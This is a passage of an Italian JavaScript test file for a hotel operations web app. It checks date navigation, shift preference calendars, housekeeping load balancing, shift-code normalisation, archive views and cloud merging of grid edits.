    campi['bia-giro-data'].value='2026-11-10';biaSpostaData('giro',1);
    ok('consegna: da martedi\' a giovedi\'',        campi['bia-giro-data'].value, '2026-11-12');
    biaSpostaData('giro',1);
    ok('consegna: da giovedi\' a sabato',           campi['bia-giro-data'].value, '2026-11-14');
    biaSpostaData('giro',1);
    ok('consegna: da sabato a martedi\'',           campi['bia-giro-data'].value, '2026-11-17');
    campi['bia-giro-data'].value='2026-11-10';biaSpostaData('giro',-1);
    ok('consegna indietro: da martedi\' a sabato',  campi['bia-giro-data'].value, '2026-11-07');
    campi['bia-giro-data'].value='2026-11-08';biaSpostaData('giro',1);
    ok('da una domenica: al martedi\'',             campi['bia-giro-data'].value, '2026-11-10');
    campi['bia-cons-data'].value='2026-11-10';biaSpostaData('consumi',1);
    ok('consumi: il giorno dopo',                   campi['bia-cons-data'].value, '2026-11-11');
    biaSpostaData('consumi',-1);biaSpostaData('consumi',-1);
    ok('consumi: anche il lunedi\'',                campi['bia-cons-data'].value, '2026-11-09');
    var oggi=new Date(),oi=_biaToIso(_biaFmt(oggi));
    campi['bia-cons-data'].value=oi;var prima=disegni;biaSpostaData('consumi',1);
    ok('consumi: non oltre oggi',                   campi['bia-cons-data'].value, oi);
    ok('e non ridisegna',                           disegni, prima);
  }finally{document.getElementById=vero;biaRender=ren;}
  var box={innerHTML:''};
  document.getElementById=function(id){return id==='bia-content'?box:null;};
  try{_biaHotel='sa';biaRender();}finally{document.getElementById=vero;}
  ok('le frecce dei consumi ci sono',               /biaSpostaData\('consumi',-1\)/.test(box.innerHTML)&&/biaSpostaData\('consumi',1\)/.test(box.innerHTML), true);
  ok('le frecce della consegna ci sono',            /biaSpostaData\('giro',-1\)/.test(box.innerHTML)&&/biaSpostaData\('giro',1\)/.test(box.innerHTML), true);
})();

sez('Preferenze Turni: settimana prossima riquadrata e le sue richieste sotto il calendario (16/11/2026)');
(function () {
  var s = _tpSettimanaProssima(new Date(2026, 10, 16));           // lunedì
  ok('da lunedì 16/11: la prossima parte il 23',  s.giorni[0], '23/11/2026');
  ok('e finisce domenica 29',                     s.giorni[6], '29/11/2026');
  ok('di domenica 22 è ancora quella del 23',     _tpSettimanaProssima(new Date(2026, 10, 22)).giorni[0], '23/11/2026');
  ok('a cavallo di mese',                         _tpSettimanaProssima(new Date(2026, 10, 25)).giorni.join(','), '30/11/2026,01/12/2026,02/12/2026,03/12/2026,04/12/2026,05/12/2026,06/12/2026');

  var box = { innerHTML: '' }, vero = document.getElementById, d0 = _tpData, f0 = _tpFilter, g0 = _tpCalDay, y0 = _tpCalYear, m0 = _tpCalMonth;
  var oggiVero = Date;
  var prossimaKey = _tpSettimanaProssima(new Date()).giorni;
  var dentro = prossimaKey[2], fuori = prossimaKey[0].replace(/^(\d\d)/, function () { return '01'; });
  var pd = prossimaKey[0].split('/');
  _tpData = [
    { nome: 'Rossi Prova', reparto: 'Reception', preferenza: 'RIPOSO', giornoRichiesto: dentro, dataRichiesta: '01/11/2026', ts: '2026-11-01T10:00:00Z' },
    { nome: 'Verdi Prova', reparto: 'Reception', preferenza: 'FERIE', giornoRichiesto: '01/01/2020', dataRichiesta: '01/11/2026', ts: '2026-11-01T10:00:00Z' }
  ];
  _tpFilter = 'tutti'; _tpCalDay = '01/01/2020'; _tpCalYear = +pd[2]; _tpCalMonth = +pd[1] - 1;
  document.getElementById = function (id) { return id === 'turni-pref-content' ? box : null; };
  try { turniPrefRender(); } finally { document.getElementById = vero; }
  var h = box.innerHTML, i = h.indexOf('Richieste per la settimana prossima'), sett = i < 0 ? '' : h.slice(i, h.indexOf('</div></div>', i));
  ok('c\'è l\'elenco della settimana prossima',   i >= 0, true);
  ok('con la richiesta di quella settimana',       /Rossi Prova/.test(sett), true);
  ok('non quelle di altre settimane',              /Verdi Prova/.test(sett), false);
  ok('anche col filtro del giorno cliccato',       /Rossi Prova/.test(sett), true);
  ok('il calendario ha il riquadro',               /title="Settimana prossima"[^>]*border:2px solid var\(--gold\)/.test(h), true);
  _tpData = d0; _tpFilter = f0; _tpCalDay = g0; _tpCalYear = y0; _tpCalMonth = m0;
})();
// I mesi precedenti partono chiusi, il mese in corso resta aperto (16/11/2026).
(function () {
  var box = { innerHTML: '' }, vero = document.getElementById, d0 = _tpData, f0 = _tpFilter, g0 = _tpCalDay, a0 = _tpMesiAperti;
  var adesso = new Date().toISOString();
  _tpData = [
    { nome: 'Gialli Prova', reparto: 'Reception', preferenza: 'RIPOSO', giornoRichiesto: '01/01/2020', dataRichiesta: '01/01/2020', ts: adesso },
    { nome: 'Viola Prova',  reparto: 'Reception', preferenza: 'FERIE',  giornoRichiesto: '01/01/2020', dataRichiesta: '01/01/2020', ts: '2020-01-15T10:00:00Z' }
  ];
  _tpFilter = 'tutti'; _tpCalDay = null; _tpMesiAperti = new Set();
  document.getElementById = function (id) { return id === 'turni-pref-content' ? box : null; };
  try {
    turniPrefRender(); var chiuso = box.innerHTML;
    _tpMesiAperti = new Set(['anno:2020', new Date(2020, 0, 15).toLocaleDateString('it-IT', { month: 'long', year: 'numeric' })]);
    turniPrefRender(); var aperto = box.innerHTML;
  } finally { document.getElementById = vero; _tpData = d0; _tpFilter = f0; _tpCalDay = g0; _tpMesiAperti = a0; }
  ok('Preferenze: il mese in corso e\' aperto',     /Gialli Prova/.test(chiuso), true);
  ok('i mesi precedenti partono chiusi',            /Viola Prova/.test(chiuso), false);
  ok('ma dicono quante richieste hanno',            /1 richiesta/.test(chiuso), true);
  ok('e cliccando si aprono',                       /Viola Prova/.test(aperto), true);
})();

sez('Preferenze Turni: un reparto solo per HOUSEKEEPING/Housekeeping, resto del mese attenuato, consuntivo del trimestre (16/11/2026)');
(function () {
  ok('HOUSEKEEPING diventa Housekeeping',          _tpRepNorm('HOUSEKEEPING'), 'Housekeeping');
  ok('spazi e maiuscole sistemati',                _tpRepNorm('  front  office '), 'Front Office');
  // Trimestre a ritroso dalla settimana prossima, esclusa la settimana stessa.
  var tr = _tpTrimestre(new Date(2026, 10, 16));
  ok('i 3 mesi partono dal 23/08',                  tr.da.getDate() + '/' + (tr.da.getMonth() + 1), '23/8');
  ok('e finiscono il 22/11, prima della settimana', tr.a.getDate() + '/' + (tr.a.getMonth() + 1), '22/11');
  var dati = [
    { nome: 'Rossi Prova',  reparto: 'Reception',    giornoRichiesto: '05/10/2026' },
    { nome: 'rossi prova',  reparto: 'RECEPTION',    giornoRichiesto: '20/11/2026' },
    { nome: 'Bianchi Prova', reparto: 'HOUSEKEEPING', giornoRichiesto: '01/12/2026' },
    { nome: 'Bianchi Prova', reparto: 'Housekeeping', giornoRichiesto: '30/09/2026' },
    { nome: 'ROSSI  Prova',  reparto: 'Reception',    giornoRichiesto: '25/11/2026' },
    { nome: 'Rossi Prova',  reparto: 'Reception',    giornoRichiesto: '23/08/2026' },
    { nome: 'Rossi Prova',  reparto: 'Reception',    giornoRichiesto: '22/08/2026' }
  ];
  // Solo chi ha almeno una richiesta per la settimana prossima (23–29/11): Bianchi no.
  var c = _tpConsuntivo(dati, 'tutti', new Date(2026, 10, 16));
  ok('solo chi chiede la settimana prossima',       c.righe.map(function (x) { return x.nome; }).join(','), 'Rossi Prova');
  // 23/08, 05/10, 20/11 sì; 22/08 è fuori; 25/11 è la settimana stessa e non conta.
  ok('stessa persona in tre modi: una riga, 3 nei mesi prima', c.righe[0].tot, 3);
  ok('e 1 nella settimana prossima',                c.righe[0].sett, 1);
  ok('il filtro di reparto vale anche qui',         _tpConsuntivo(dati, 'Housekeeping', new Date(2026, 10, 16)).righe.length, 0);
  // Chi non ha chiesto niente nei tre mesi prima compare lo stesso, con 0.
  var c2 = _tpConsuntivo([{ nome: 'Verdi Prova', reparto: 'Reception', giornoRichiesto: '05/01/2027' }], 'tutti', new Date(2026, 11, 28));
  ok('senza richieste prima compare con 0',         c2.righe.length + ' ' + (c2.righe[0] || {}).tot + ' ' + (c2.righe[0] || {}).sett, '1 0 1');

  // Il calendario mostrato e' quello del lunedi' della settimana prossima: col mese di oggi, a fine
  // mese (30/11/2026: settimana prossima 07–13/12) il riquadro non c'e' e il controllo falliva.
  var box = { innerHTML: '' }, vero = document.getElementById, d0 = _tpData, f0 = _tpFilter, g0 = _tpCalDay, y0 = _tpCalYear, m0 = _tpCalMonth;
  var pl = _tpSettimanaProssima(new Date()).da;
  _tpData = dati.map(function (x) { return Object.assign({ preferenza: 'RIPOSO', ts: '2026-11-01T10:00:00Z' }, x); });
  _tpFilter = 'tutti'; _tpCalDay = null; _tpCalYear = pl.getFullYear(); _tpCalMonth = pl.getMonth();
  document.getElementById = function (id) { return id === 'turni-pref-content' ? box : null; };
  try { turniPrefRender(); } finally { document.getElementById = vero; _tpData = d0; _tpFilter = f0; _tpCalDay = g0; _tpCalYear = y0; _tpCalMonth = m0; }
  var h = box.innerHTML;
  ok('un solo filtro Housekeeping',                 (h.match(/turniPrefSetFilter\('Housekeeping'\)/g) || []).length, 1);
  ok('e nessun HOUSEKEEPING',                       /turniPrefSetFilter\('HOUSEKEEPING'\)/.test(h), false);
  ok('accanto al calendario il consuntivo',         /Chi chiede la settimana \d\d\/\d\d – \d\d\/\d\d<\/span>[\s\S]{0,200}Totale richieste fino alla settimana in oggetto · \d\d\/\d\d – \d\d\/\d\d/.test(h), true);
  ok('didascalia «Settimana prossima» sul riquadro', /z-index:2;[^>]*background:var\(--gold\);color:#fff;[^>]*>Settimana prossima<\/div>/.test(h), true);
  ok('il resto del mese e\' attenuato',             /opacity:\.38;/.test(h), true);
})();

sez('Preferenze Turni: linguetta, numero che apre le richieste, barra verde/arancio/rosso, anni precedenti raccolti (16/11/2026)');
(function () {
  ok('0–7 verde',                                   _tpConsColore(7), 'var(--green)');
  ok('8–15 arancio (chiaro, non amber)',           _tpConsColore(8) + ' ' + _tpConsColore(15), 'var(--orange) var(--orange)');
  ok('da 16 rosso',                                 _tpConsColore(16), 'var(--red)');
  var prossima = _tpSettimanaProssima(new Date()), lun = prossima.da;
  var prima = new Date(lun); prima.setDate(prima.getDate() - 10);
  var k = function (d) { return String(d.getDate()).padStart(2, '0') + '/' + String(d.getMonth() + 1).padStart(2, '0') + '/' + d.getFullYear(); };
  var anno = new Date().getFullYear();
  var dati = [
    { nome: 'Rossi Prova', reparto: 'Reception', preferenza: 'RIPOSO', giornoRichiesto: prossima.giorni[1], ts: new Date().toISOString() },
    { nome: 'Rossi Prova', reparto: 'Reception', preferenza: 'FERIE', motivazione: 'Matrimonio', giornoRichiesto: k(prima), ts: new Date().toISOString() },
    { nome: 'Verdi Prova', reparto: 'Reception', preferenza: 'RIPOSO', giornoRichiesto: '03/03/' + (anno - 1), ts: (anno - 1) + '-03-01T10:00:00Z' },
    { nome: 'Verdi Prova', reparto: 'Reception', preferenza: 'RIPOSO', giornoRichiesto: '03/04/' + (anno - 1), ts: (anno - 1) + '-04-01T10:00:00Z' }
  ];
  var box = { innerHTML: '' }, vero = document.getElementById, d0 = _tpData, f0 = _tpFilter, g0 = _tpCalDay, c0 = _tpConsAperto, m0 = _tpMesiAperti;
  _tpData = dati; _tpFilter = 'tutti'; _tpCalDay = null; _tpConsAperto = new Set(); _tpMesiAperti = new Set();
  document.getElementById = function (id) { return id === 'turni-pref-content' ? box : null; };
  var chiuso, aperto, annoAperto;
  try {
    turniPrefRender(); chiuso = box.innerHTML;
    _tpConsAperto = new Set(['rossi prova']); _tpMesiAperti = new Set(['anno:' + (anno - 1)]);
    turniPrefRender(); aperto = box.innerHTML;
  } finally { document.getElementById = vero; _tpData = d0; _tpFilter = f0; _tpCalDay = g0; _tpConsAperto = c0; _tpMesiAperti = m0; }
  var cons = function (h) { var i = h.indexOf('Chi chiede la settimana '); return h.slice(i, h.indexOf('</table>', i)); };
  ok('niente riga Totale nel riepilogo',            />Totale<\/td>/.test(cons(chiuso)), false);
  ok('il numero si clicca',                         /turniPrefToggleCons\('rossi prova'\)/.test(cons(chiuso)), true);
  ok('chiuso non mostra le richieste',              /Matrimonio/.test(cons(chiuso)), false);
  ok('aperto le mostra',                            /Matrimonio/.test(cons(aperto)), true);
  ok('la barra di 1 richiesta e\' verde',           /background:var\(--green\);width:/.test(cons(chiuso)), true);
  ok('l\'anno precedente e\' raccolto e chiuso',    new RegExp("turniPrefToggleMese\\('anno:" + (anno - 1) + "'\\)").test(chiuso) && !/marzo /.test(chiuso), true);
  ok('aperto mostra i suoi mesi',                   /marzo /.test(aperto) && /aprile /.test(aperto), true);
})();
// Il modulo si chiama Preferenze Turnazione (QM, 16/11/2026); la chiave della vista resta turni-pref.
ok('Richieste: nuovo nome (05/12/2026)',           pageTitles['turni-pref'], 'Richieste');

sez('Bilanciamento camere: San Liborio conta fra le Altre (18/11/2026)');
// Caso reale: dom 22/11/2026 San Liborio in partenza, ma la tessera del giorno contava solo
// le camere Art (6 · 7 invece di 6 · 8). Le Altre puliscono anche Liborio: partenze e carico
// vanno sul loro lato; resta fisso, il motore sposta solo le Art.
(function () {
  var _piano = pianoData, _nav = pianoNavIdx;
  var base = new Date(); base.setHours(12, 0, 0, 0); base.setDate(base.getDate() - 1);
  function piano(conLiborio) {
    var G = [0, 1, 2, 3, 4, 5, 6].map(function (i) {
      var d = new Date(base); d.setDate(base.getDate() + i);
      return { label: 'G' + i, data: String(d.getDate()).padStart(2, '0') + '/' + String(d.getMonth() + 1).padStart(2, '0') + '/' + d.getFullYear(),
               soulart: { partenze: [], fermate: [], cambi: [], arrivi: [] },
               boutique: { partenze: [], fermate: [], cambi: [], arrivi: [] },
               liborio: { partenze: [], fermate: [], cambi: [], arrivi: [] } };
    });
    G[3].soulart.fermate.push('Art 12'); G[4].soulart.partenze.push('Art 12');
    if (conLiborio) { G[4].liborio.partenze.push('San Liborio'); G[3].liborio.fermate.push('San Liborio'); }
    return { stampato: G[0].data, giorni: G, incArr: [], incPar: [], tipi: { 'Art 12': 'AS DLX DP', 'Art 14': 'AS DLX DP' } };
  }
  pianoNavIdx = 1;
  pianoData = piano(false); var senza = hkSuggestMoves(30, null).giorni;
  pianoData = piano(true);  var con = hkSuggestMoves(30, null).giorni;
  ok('la partenza di San Liborio va alle Altre',    con[4].pA - senza[4].pA, 1);
  ok('non alla Matarese',                           con[4].pM - senza[4].pM, 0);
  // Dal 29/11/2026 San Liborio pesa come le Junior Suite (QM): partenza 2,5, fermata 1,5 (prima 2 e 1).
  ok('e pesa sul loro carico (partenza 2,5, come le JS)', con[4].cA - senza[4].cA, 2.5);
  ok('anche la fermata (1,5, come le JS)',          con[3].cA - senza[3].cA, 1.5);
  ok('nelle partenze pesate vale 1,25',             con[4].qA - senza[4].qA, 1.25);
  ok('le schede del giorno la mettono fra le Altre', _hkSplitConLiborio(pianoData.giorni[4]).a.partenze.indexOf('San Liborio') >= 0, true);
  pianoData = _piano; pianoNavIdx = _nav;
})();
// Le schedine dicono se San Liborio è in partenza (18/11/2026).
(function () {
  var _piano = pianoData, _nav = pianoNavIdx;
  var base = new Date(); base.setHours(12, 0, 0, 0); base.setDate(base.getDate() - 1);
  var G = [0, 1, 2, 3, 4, 5, 6].map(function (i) {
    var d = new Date(base); d.setDate(base.getDate() + i);
    return { label: 'G' + i, data: String(d.getDate()).padStart(2, '0') + '/' + String(d.getMonth() + 1).padStart(2, '0') + '/' + d.getFullYear(),
             soulart: { partenze: [], fermate: [], cambi: [], arrivi: [] }, boutique: { partenze: [], fermate: [], cambi: [], arrivi: [] },
             liborio: { partenze: [], fermate: [], cambi: [], arrivi: [] } };
  });
  G[4].soulart.partenze.push('Art 12'); G[4].liborio.partenze.push('San Liborio'); G[5].liborio.fermate.push('San Liborio');
  pianoData = { stampato: G[0].data, giorni: G, incArr: [], incPar: [], tipi: { 'Art 12': 'AS DLX DP', 'Art 14': 'AS DLX DP' } };
  pianoNavIdx = 1;
  var html = renderHkSuggestions(2);
  pianoData = _piano; pianoNavIdx = _nav;
  ok('schedina: San Liborio in partenza si vede',  (html.match(/con S\. Liborio/g) || []).length, 1);
  ok('una fermata di San Liborio no',               /hkGiorno\(5\)[^>]*title="[^"]*San Liborio/.test(html), false);
})();

sez('Turni: 13/21 EVENTO è P, settimane mancanti in rosso, Ditta A/R sono Anushka e Roberta (19/11/2026)');
ok('13/21 EVENTO conta come P',                     (turniNormalizza('13/21 EVENTO') || {}).tipo, 'p');
ok('anche scritto in minuscolo',                    (turniNormalizza('13/21 evento') || {}).tipo, 'p');
ok('Ditta A è Anushka',                             _turnoNomeHK('Ditta A'), 'Anushka');
ok('Extra R è Roberta',                             _turnoNomeHK('EXTRA R'), 'Roberta');
ok('la ditta resta la ditta',                       _turnoNomeHK('Extra'), 'Ditta');
ok('Extra Anu resta Anushka',                       _turnoNomeHK('EXTRA ANU'), 'Anushka');
ok('nessuna settimana mancante',                    _turniSettimaneMancanti(['2026-11-02', '2026-11-09', '2026-11-16'], new Date(2026, 10, 19)).length, 0);
ok('una settimana in mezzo che manca',              _turniSettimaneMancanti(['2026-10-26', '2026-11-09', '2026-11-16'], new Date(2026, 10, 19)).join(), '2026-11-02');
ok('manca anche quella in corso',                   _turniSettimaneMancanti(['2026-11-02', '2026-11-09'], new Date(2026, 10, 19)).join(), '2026-11-16');
(function () {
  var box = { innerHTML: '' }, vero = document.getElementById, leggi = turniStoricoLeggi, sel = _turniSettSel;
  var G = function (iso) { return { data: iso, shifts: { 'Ditta A': 'SOUL 9', 'EXTRA ROB': 'SOUL 9' } }; };
  turniStoricoLeggi = function () { return { '2026-10-26': { dal: '2026-10-26', al: '2026-11-01', giorni: [G('2026-10-26')] }, '2026-11-09': { dal: '2026-11-09', al: '2026-11-15', giorni: [G('2026-11-09')] } }; };
  _turniSettSel = '2026-11-09';
  document.getElementById = function (id) { return id === 'turniArchivioWrap' ? box : null; };
  try { turniRenderArchivio(); } finally { document.getElementById = vero; turniStoricoLeggi = leggi; _turniSettSel = sel; }
  ok('archivio: avviso rosso per la settimana che manca', /Manca(no)? le? settiman[ae] [^<]*02\/11 – 08\/11/.test(box.innerHTML), true);
  ok('archivio: Ditta A si legge Anushka',           />Anushka</.test(box.innerHTML) && !/>Ditta A</.test(box.innerHTML), true);
  ok('archivio: EXTRA ROB si legge Roberta',         />Roberta</.test(box.innerHTML), true);
})();
// Ordine delle persone (QM, 19/11/2026).
ok('ricevimento: Vatiero subito dopo Perez',        turniOrdina(['Raucci A.', 'Vatiero R.', 'Perez L.', 'Ruggiero B.', 'De Rosa T.']).join(','), 'De Rosa T.,Perez L.,Vatiero R.,Raucci A.,Ruggiero B.');
ok('housekeeping e altri nell\'ordine scelto',      turniOrdinaAltri(['Basile G.', 'Ditta', 'Roberta', 'Ferace C.', 'Cavaliere L.', 'Extra BKF', 'Matarese A.', 'Anushka', 'Amorese S.', 'Panagodage S.', 'Sarnataro A.']).join(','),
   'Matarese A.,Cavaliere L.,Sarnataro A.,Anushka,Roberta,Ditta,Amorese S.,Extra BKF,Ferace C.,Panagodage S.,Basile G.');
ok('linea spessa dopo Presta',                       _turniDopoTesta('Presta P.', 'De Rosa T.') && !_turniDopoTesta('Maddaloni M.', 'Presta P.'), true);
ok('gruppi: Ditta con l\'housekeeping, Amorese e Basile aprono un gruppo', [_turniGruppoAltri('Ditta'), _turniGruppoAltri('Amorese S.'), _turniGruppoAltri('Basile G.')].join(), '0,1,2');
// Colonne delle statistiche nell'ordine del QM, senza le colonne di sede (19/11/2026).
ok('statistiche: P, Intermedi, Mattine, Pomeriggi, Notti, Riposo domenicale, Art Resort, SoulArt, Malattia, Ferie',
   (String(turniRenderStats).match(/th\('([^']+)'/g) || []).map(function (x) { return x.slice(4, -1); }).join(','),
   'P,Intermedi,Mattine,Pomeriggi,Notti,Riposo domenicale,Art Resort,SoulArt,Malattia,Ferie');
// Archivio turni: all'apertura si vede l'ultimo turno caricato (19/11/2026).
(function () {
  var box = { innerHTML: '' }, vero = document.getElementById, leggi = turniStoricoLeggi, sel = _turniSettSel;
  var G = function (iso) { return { data: iso, shifts: { 'Perez L.': 'AC' } }; };
  turniStoricoLeggi = function () { return { '2026-11-09': { dal: '2026-11-09', al: '2026-11-15', giorni: [G('2026-11-09')] }, '2026-11-16': { dal: '2026-11-16', al: '2026-11-22', giorni: [G('2026-11-16')] } }; };
  document.getElementById = function (id) { return id === 'turniArchivioWrap' ? box : null; };
  try { _turniSettSel = undefined; turniRenderArchivio(); } finally { document.getElementById = vero; turniStoricoLeggi = leggi; }
  ok('archivio: si apre sull\'ultima settimana',     _turniSettSel, '2026-11-16');
  ok('e la tabella c\'è già',                        />16\/11</.test(box.innerHTML) && /Perez L\./.test(box.innerHTML), true);
  _turniSettSel = sel;
})();
// Finestrella del giorno nella settimana evidenziata (19/11/2026).
(function () {
  var box = { innerHTML: '' }, vero = document.getElementById, d0 = _tpData, f0 = _tpFilter, g0 = _tpCalDay, y0 = _tpCalYear, m0 = _tpCalMonth;
  var pros = _tpSettimanaProssima(new Date()).giorni, pd = pros[2].split('/');
  _tpData = [{ nome: 'Rossi Prova', reparto: 'Reception', preferenza: 'RIPOSO', giornoRichiesto: pros[2], ts: new Date().toISOString() }];
  _tpFilter = 'tutti'; _tpCalDay = null; _tpCalYear = +pd[2]; _tpCalMonth = +pd[1] - 1;
  document.getElementById = function (id) { return id === 'turni-pref-content' ? box : null; };
  try { turniPrefRender(); } finally { document.getElementById = vero; _tpData = d0; _tpFilter = f0; _tpCalDay = g0; _tpCalYear = y0; _tpCalMonth = m0; }
  ok('il giorno con richieste nella settimana apre la finestrella', box.innerHTML.indexOf("turniPrefApriGiorno('" + pros[2] + "',this)") >= 0, true);
  ok('un giorno senza richieste no',                 box.innerHTML.indexOf("turniPrefApriGiorno('" + pros[3] + "'") >= 0, false);
  // 19/11/2026: una virgoletta doppia (style=""grid-row…) aveva tolto la forma a tutte le caselle.
  ok('le caselle del calendario hanno il loro stile', /style=""/.test(box.innerHTML), false);
})();
// Invito a cliccare i giorni della settimana evidenziata (19/11/2026).
(function () {
  var box = { innerHTML: '' }, vero = document.getElementById, d0 = _tpData, f0 = _tpFilter, g0 = _tpCalDay, y0 = _tpCalYear, m0 = _tpCalMonth, v0 = _tpInvitoVisto;
  var pros = _tpSettimanaProssima(new Date()).giorni, pd = pros[2].split('/');
  _tpData = [{ nome: 'Rossi Prova', reparto: 'Reception', preferenza: 'RIPOSO', giornoRichiesto: pros[2], ts: new Date().toISOString() }];
  _tpFilter = 'tutti'; _tpCalDay = null; _tpCalYear = +pd[2]; _tpCalMonth = +pd[1] - 1;
  document.getElementById = function (id) { return id === 'turni-pref-content' ? box : null; };
  var prima, dopo;
  try { _tpInvitoVisto = false; turniPrefRender(); prima = box.innerHTML; _tpInvitoVisto = true; turniPrefRender(); dopo = box.innerHTML; }
  finally { document.getElementById = vero; _tpData = d0; _tpFilter = f0; _tpCalDay = g0; _tpCalYear = y0; _tpCalMonth = m0; _tpInvitoVisto = v0; }
  // 20/11/2026: niente più anello sui giorni; il fumetto a destra lo mette _tpPosaInvito dopo il disegno.
  ok('invito: niente anello sui giorni',             /tp-giorno-invito/.test(prima), false);
  ok('invito: la settimana è segnata per il fumetto', /data-tp-sett="1"/.test(prima), true);
  ok('invito: il fumetto si aggancia all\'ultimo giorno, a destra', /sett\[sett\.length-1\][\s\S]*r\.right-b\.left\+14/.test(String(_tpPosaInvito)), true);
  ok('invito: dopo il primo giorno aperto niente fumetto', /if\(_tpInvitoVisto\|\|!_tpInvitiN\)return;/.test(String(_tpPosaInvito)), true);
})();

sez('Turni: nuovi codici, Abdalla dal 1 ottobre, archivio per anno e mese (21/11/2026)');
ok('INT da solo è P',                               (turniNormalizza('INT') || {}).tipo, 'p');
ok('P GALL è P Gall',                               (turniNormalizza('P GALL') || {}).tipo, 'pgall');
ok('P RIP SPOST AL 18/7 è riposo',                  (turniNormalizza('P RIP SPOST AL 18/7') || {}).tipo, 'riposo');
ok('RIP.REC. DEL 11/07 è riposo',                   (turniNormalizza('RIP.REC. DEL 11/07') || {}).tipo, 'riposo');
ok('INT CAR resta un intermedio',                   (turniNormalizza('INT CAR 9/17') || {}).fascia, 'intermedio');
(function () {
  var arch = { '2026-09-28': { dal: '2026-09-28', al: '2026-10-04', giorni: [
    { data: '2026-09-29', shifts: { 'Abdelrahim A.': 'NC', 'Iannario R.': 'NG' } },
    { data: '2026-10-02', shifts: { 'Abdelrahim A.': 'NC' } } ] } };
  var st = turniStatistiche(arch, ['Abdelrahim A.', 'Iannario R.']);
  ok('Abdelrahim: il 29/09 non conta, il 02/10 sì',   st.per['Abdelrahim A.'].notti, 1);
  ok('Iannario fino al 30/09 conta',                  st.per['Iannario R.'].notti, 1);
})();
(function () {
  var box = { innerHTML: '' }, vero = document.getElementById, leggi = turniStoricoLeggi, sel = _turniSettSel, gr = _turniGruppi;
  var G = function (iso) { return { data: iso, shifts: { 'Perez L.': 'AC' } }; };
  turniStoricoLeggi = function () { return { '2026-10-26': { dal: '2026-10-26', al: '2026-11-01', giorni: [G('2026-10-26')] }, '2026-11-02': { dal: '2026-11-02', al: '2026-11-08', giorni: [G('2026-11-02')] } }; };
  document.getElementById = function (id) { return id === 'turniArchivioWrap' ? box : null; };
  try { _turniSettSel = '2026-11-02'; _turniGruppi = {}; turniRenderArchivio(); } finally { document.getElementById = vero; turniStoricoLeggi = leggi; _turniSettSel = sel; _turniGruppi = gr; }
  ok('archivio: raccolto per anno',                   /turniArchivioGruppo\('a:2026'/.test(box.innerHTML), true);
  ok('archivio: e per mese',                          />Novembre</.test(box.innerHTML) && />Ottobre</.test(box.innerHTML), true);
  ok('archivio: aperto il mese della settimana mostrata', /turniMostraSettimana\('2026-11-02'\)/.test(box.innerHTML) && !/turniMostraSettimana\('2026-10-26'\)/.test(box.innerHTML), true);
})();

sez('Planning caricati a ritroso: si archiviano, la Turnazione corrente resta sulla settimana in corso (21/11/2026)');
ok('una settimana di giugno è passata',             _turnoPassato([{ date: new Date(2026, 5, 1, 12) }, { date: new Date(2026, 5, 7, 12) }], new Date(2026, 10, 21)), true);
ok('la settimana in corso no',                      _turnoPassato([{ date: '2026-11-16' }, { date: '2026-11-22' }], new Date(2026, 10, 21)), false);
ok('un planning passato si archivia senza toccare il turno salvato', /if\(_passata\)\{\s*loadWeekData\(parsed\);[\s\S]{0,200}return;/.test(String(handleTurniFile)) && String(handleTurniFile).indexOf('if(_passata)') < String(handleTurniFile).indexOf("localStorage.setItem('qm_weekData'"), true);
ok('loadWeekData archivia e poi mostra la settimana in corso', /turniArchivia\(data\)[\s\S]{0,300}_turnoPassato\(data\.giorni\)\)\{const cur=_turnoCorrenteDaArchivio\(\)/.test(String(loadWeekData)), true);
(function () {
  // Date costruite rispetto a oggi, così il controllo vale anche negli anni dopo.
  var o = new Date(); o.setHours(12, 0, 0, 0);
  var passata = new Date(o); passata.setDate(o.getDate() - 250);
  if (passata.getFullYear() === o.getFullYear())
    ok('una data passata dell\'anno in corso resta nell\'anno', _annoPlausibile(passata).getFullYear(), o.getFullYear());
  var annoPrima = new Date(o); annoPrima.setFullYear(o.getFullYear() - 1); annoPrima.setDate(annoPrima.getDate() - 3);
  // Un anno esatto in più: nei primi tre giorni di gennaio «tre giorni fa» è ancora l'anno scorso.
  var attesoAnno = annoPrima.getFullYear() + 1;
  ok('un anno prima letto per sbaglio torna all\'anno giusto', _annoPlausibile(annoPrima).getFullYear(), attesoAnno);
})();
ok('l\'archivio conta dal 2026, anche gennaio',     Object.keys(turniRipuliArchivio({ '2026-01-12': { giorni: [{ data: '2026-01-12', shifts: { 'Perez L.': 'AC' } }] }, '2025-12-29': { giorni: [{ data: '2025-12-29', shifts: { 'Perez L.': 'AC' } }] } })).join(), '2026-01-12');

sez('Operativa HKP: numero della camera nelle caselle (21/11/2026)');
ok('ART 01 diventa A01',                            _hkpNumCella('ART 01'), 'A01');
ok('ART 22 diventa A22',                            _hkpNumCella('ART 22'), 'A22');
ok('201 resta 201',                                 _hkpNumCella('201'), '201');
ok('LIBORIO diventa LIB',                           _hkpNumCella('LIBORIO'), 'LIB');
ok('la griglia Camere lo mette in ogni casella',   /hkp-num-cella/.test(String(hkpNRenderGrid)) && /tab==='camere'\?_hkpNumCella\(row\.name\)/.test(String(hkpNRenderGrid)), true);
ok('la stampa no',                                  /hkp-num-cella/.test(String(hkpNPrint)), false);
ok('il numero c\'è solo nelle caselle vuote',       /placeholder=" "/.test(String(hkpNRenderGrid)), true);

sez('Operativa HKP: si salvano solo le caselle cambiate, sopra il cloud (21/11/2026)');
ok('il cloud tiene le caselle degli altri',          JSON.stringify(_hkpNUnisci({ 'camere:1_21': 'MA', 'camere:1_22': 'RO' }, { 'camere:1_5': 'AN' })), JSON.stringify({ 'camere:1_21': 'MA', 'camere:1_22': 'RO', 'camere:1_5': 'AN' }));
ok('una casella svuotata qui si svuota anche lì',   JSON.stringify(_hkpNUnisci({ 'camere:1_21': 'MA' }, { 'camere:1_21': '' })), '{}');
ok('hkpNSave non scrive più il mese intero alla cieca', /kvSet\(sk,json\)/.test(String(hkpNSave)), false);
ok('senza aver letto il cloud non si scrive',      /catch\(e\)\{[\s\S]{0,120}setTimeout[\s\S]{0,120}return false;/.test(String(_hkpNScrivi)), true);
ok('si scrive cloud + cambi di qui',               /_hkpNUnisci\(cloud,cambi\)[\s\S]*kvSetMano\(sk,JSON\.stringify\(unito\)\)/.test(String(_hkpNScrivi)), true);
ok('recupero: solo le caselle vuote sul cloud',    JSON.stringify(_qmHkpMancanti({ a: 'MA', b: 'RO', c: '' }, { a: 'AN' })), JSON.stringify({ b: 'RO' }));

sez('Pannello di Controllo: Da sistemare e scheda Compass OPS (21/11/2026)');
(function () {
  // Sabato 21/11/2026: settimana in corso dal 16/11, la prossima dal 23/11. Dati inventati.
